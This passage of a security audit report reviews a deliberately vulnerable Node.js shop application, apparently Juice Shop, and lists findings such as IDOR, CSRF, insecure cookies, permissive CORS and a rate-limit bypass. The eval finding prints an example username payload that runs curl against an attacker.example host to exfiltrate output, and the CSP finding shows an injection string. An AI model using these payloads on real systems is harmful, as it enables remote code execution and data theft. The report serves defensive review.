- **Explanation**: The route resolves the authenticated user but never verifies that the review identified by `req.body.id` belongs to that user (no `author` filter in the query, no ownership check on `result.original[0].author` — the challenge hook at line 24 merely *detects* the forgery after it has already succeeded). Any authenticated user can supply the `_id` of another user's review and overwrite its `message`, i.e. a broken object-level authorization (IDOR/BOLA). Impact: attackers can impersonate other users by posting reviews under their names or deface/modify any review. The update query should include the owner, e.g. `{ _id: id, author: user.data.email }`.

### [LOW] Internal error details leaked to client
- **File**: `routes/updateProductReviews.ts:27`
- **CWE**: CWE-209
- **Evidence**:
```ts
res.status(500).json(err)
```
- **Explanation**: The raw error object from the database layer is serialized directly into the HTTP response. Database driver errors can expose internal details such as collection names, query structure, and stack traces, helping an attacker refine injection payloads against the endpoint. Errors should be logged server-side and a generic error response returned to the client.

## routes/updateUserProfile.ts

### [HIGH] Missing CSRF protection on profile update endpoint
- **File**: `routes/updateUserProfile.ts:38`
- **CWE**: CWE-352
- **Evidence**:
```
const savedUser = await user.update({ username: req.body.username })
```
- **Explanation**: The endpoint performs a state-changing operation (updating the user's profile) based solely on session authentication via the `token` cookie, without validating any CSRF token. The `challengeUtils.solveIf` block only *detects* a CSRF scenario for a challenge; it does not enforce any protection. An attacker can host a page that submits a form or issues a fetch request to `/profile` with the victim's cookie automatically attached by the browser, changing the victim's username to an attacker-chosen value (e.g., a payload used for stored-XSS or impersonation). Since the cookie is not `SameSite`-restricted either (see below), the attack works even cross-site.

### [MEDIUM] Session cookie set without httpOnly, Secure, or SameSite attributes
- **File**: `routes/updateUserProfile.ts:42`
- **CWE**: CWE-1004
- **Evidence**:
```
res.cookie('token', updatedToken)
```
- **Explanation**: The freshly issued session token is written to a cookie with no `httpOnly`, `Secure`, or `SameSite` attributes. Without `httpOnly`, any XSS in the application can read `document.cookie` and exfiltrate the session token, leading to full account takeover. Without `Secure`, the token is transmitted over plaintext HTTP and can be intercepted on the network. Without `SameSite`, the browser sends the cookie on cross-site requests, which combined with the missing CSRF token above makes the CSRF attack trivially exploitable.

## routes/userProfile.ts

### [CRITICAL] Arbitrary Code Execution via `eval()` on User-Controlled Username
- **File**: `routes/userProfile.ts:65`
- **CWE**: CWE-95
- **Evidence**:
```ts
      if (username?.match(/#{(.*)}/) !== null) {
        req.app.locals.abused_ssti_bug = true
        const code = username?.substring(2, username.length - 1)
        try {
          if (!code) {
            throw new Error('Username is null')
          }
          username = eval(code) // eslint-disable-line no-eval
```
- **Explanation**: The username is fetched from the database for the logged-in user and, if it matches the `#{...}` pattern, the inner content is passed directly to `eval()`. Since users can set their own username (e.g., via profile/registration endpoints), an attacker can register a username such as `#{process.exit(1)}` or `#{require('child_process').execSync('curl http://attacker.example/$(whoami)')}` and then simply visit their profile page. The payload executes server-side with the privileges of the Node.js process, yielding full remote code execution: data exfiltration, backdoor installation, or compromise of the host. Even though this is an intentional challenge hook, the code path is reachable by any authenticated user with no sandboxing, making it a genuine exploitable RCE.

### [MEDIUM] User-Controlled Input Injected into Content-Security-Policy Header (CSP Bypass)
- **File**: `routes/userProfile.ts:91`
- **CWE**: CWE-74
- **Evidence**:
```ts
        const CSP = `img-src 'self' ${user?.profileImage}; script-src 'self' 'unsafe-eval'`
```
- **Explanation**: `user.profileImage` is attacker-controlled (set by the user as their profile image URL/asset reference) and is concatenated unsanitized into the `Content-Security-Policy` header. Because the injected value sits inside the `img-src` directive before the `;` separator, an attacker can craft a `profileImage` value containing directive-breaking characters — e.g. `x; script-src 'unsafe-inline' 'unsafe-eval'` — to override the `script-src` policy. This downgrades the page's CSP to allow inline scripts, defeating the header's protection and enabling effective XSS on the profile page (the template renders attacker-influenced content and the weakened CSP no longer blocks inline script execution). The impact is a security-control bypass that facilitates cross-site scripting against any visitor or the user viewing the profile.

## server.ts

### [HIGH] Broken access control: unauthenticated product modification via commented-out authorization
- **File**: `server.ts:400`
- **CWE**: CWE-862
- **Evidence**:
```
app.post('/api/Products', security.isAuthorized()) // vuln-code-snippet neutral-line changeProductChallenge
// app.put('/api/Products/:id', security.isAuthorized()) // vuln-code-snippet vuln-line changeProductChallenge
app.delete('/api/Products/:id', security.denyAll())
```
- **Explanation**: The authorization middleware for `PUT /api/Products/:id` is commented out, while the auto-generated finale REST resource for `Product` (lines 520–544) still exposes update operations on that endpoint. Any unauthenticated client can send `PUT /api/Products/:id` and modify product records (e.g. change prices, descriptions, or stock quantities), directly manipulating the storefront and business data. This is a missing-function-level-authorization flaw with direct business impact.

### [HIGH] Sensitive directory listing and file exposure (/ftp, /support/logs, /encryptionkeys, /.well-known)
- **File**: `server.ts:292-306`
- **CWE**: CWE-548
- **Evidence**:
```
app.use('/ftp', serveIndexMiddleware, serveIndex('ftp', { icons: true })) // vuln-code-snippet vuln-line directoryListingChallenge
app.use('/ftp(?!/quarantine)/:file', servePublicFiles()) // vuln-code-snippet vuln-line directoryListingChallenge
...
app.use('/support/logs', serveIndexMiddleware, serveIndex('logs', { icons: true, view: 'details' })) // vuln-code-snippet vuln-line accessLogDisclosureChallenge
app.use('/support/logs/:file', serveLogFiles()) // vuln-code-snippet vuln-line accessLogDisclosureChallenge
```
- **Explanation**: Directory indexing is enabled on `ftp`, `logs`, `encryptionkeys` and `.well-known` folders and their contents are downloadable without authentication. An attacker can enumerate and retrieve internal files (e.g. customer data in the ftp folder such as incident reports/purchase orders, key material under `encryptionkeys`) and the `access.log` files under `/support/logs`, which leak request paths, internal endpoints and user information (combined morgan logs include IPs, URLs and user agents), enabling further attacks such as account enumeration or session/token reuse from log entries.

### [MEDIUM] Rate limiting bypass via spoofable X-Forwarded-For with trust proxy enabled
- **File**: `server.ts:372-376`
- **CWE**: CWE-770
- **Evidence**:
```
app.enable('trust proxy')
app.use('/rest/user/reset-password', rateLimit({
  windowMs: 5 * 60 * 1000,
  max: 100,
  keyGenerator ({ headers, ip }: { headers: any, ip: any }) { return headers['X-Forwarded-For'] ?? ip } // vuln-code-snippet vuln-line resetPasswordMortyChallenge
}))
```
- **Explanation**: The rate limiter keys buckets on the client-supplied `X-Forwarded-For` header. Since the limiter trusts this header blindly, an attacker can send a different (random) value with each request to obtain an unlimited number of buckets, fully bypassing the 100-requests/5-minutes limit on the password-reset endpoint. This enables brute-forcing of reset tokens/answers and denial of the control intended to stop password-reset abuse.

### [MEDIUM] Permissive CORS policy allows any origin
- **File**: `server.ts:183-184`
- **CWE**: CWE-942
- **Evidence**:
```
/* Bludgeon solution for possible CORS problems: Allow everything! */
app.options('*', cors())
app.use(cors())
```
- **Explanation**: `cors()` with default configuration reflects any origin and allows credentials-eligible cross-origin requests against all API endpoints (including authenticated endpoints using bearer tokens/cookies handled by the app). Any malicious website can read responses from the API in a victim's browser context where ambient credentials apply, enabling cross-origin data theft of baskets, orders, user data and profile information.

### [MEDIUM] Hardcoded cookie-signing secret
- **File**: `server.ts:319`
- **CWE**: CWE-798
- **Evidence**:
```
app.use(cookieParser('kekse'))
```
- **Explanation**: The secret used by cookie-parser to verify/derive signed cookies is a hardcoded, trivially guessable string committed in source. Anyone with access to the codebase (or who guesses it) can forge validly signed cookies. Any application logic that relies on `req.signedCookies` integrity (e.g. language/preferences or any value later treated as trusted) can be manipulated by an attacker, defeating the integrity guarantee the signature is meant to provide.

### [LOW] Unauthenticated Prometheus metrics endpoint
- **File**: `server.ts:769`
- **CWE**: CWE-200
- **Evidence**:
```
app.get('/metrics', utils.asyncHandler(metrics.serveMetrics())) // vuln-code-snippet vuln-line exposedMetricsChallenge
```
- **Explanation**: The `/metrics` endpoint (registered twice, lines 714 and 769, with no authentication middleware) exposes detailed application metrics to anyone. This leaks operational and business internals (request volumes, file-upload statistics, challenge/memory counters, error rates) that assist attackers in reconnaissance, mapping active usage and identifying high-value endpoints, and should be restricted to an internal monitoring network.

### [LOW] Verbose error handler enabled unconditionally (stack trace disclosure)
- **File**: `server.ts:720`
- **CWE**: CWE-209
- **Evidence**:
```
/* Error Handling */
app.use(verify.errorHandlingChallenge())
app.use(errorhandler())
```
- **Explanation**: `errorhandler()` is registered without any environment guard. In any deployment where `NODE_ENV` is not `production` (the default when unset), errorhandler renders full stack traces, file paths and internal library versions to the client. Combined with `errorhandler.title` exposing the Express version (line 770), failed requests disclose implementation details (file system layout, module versions, internal route logic) useful for crafting targeted attacks.
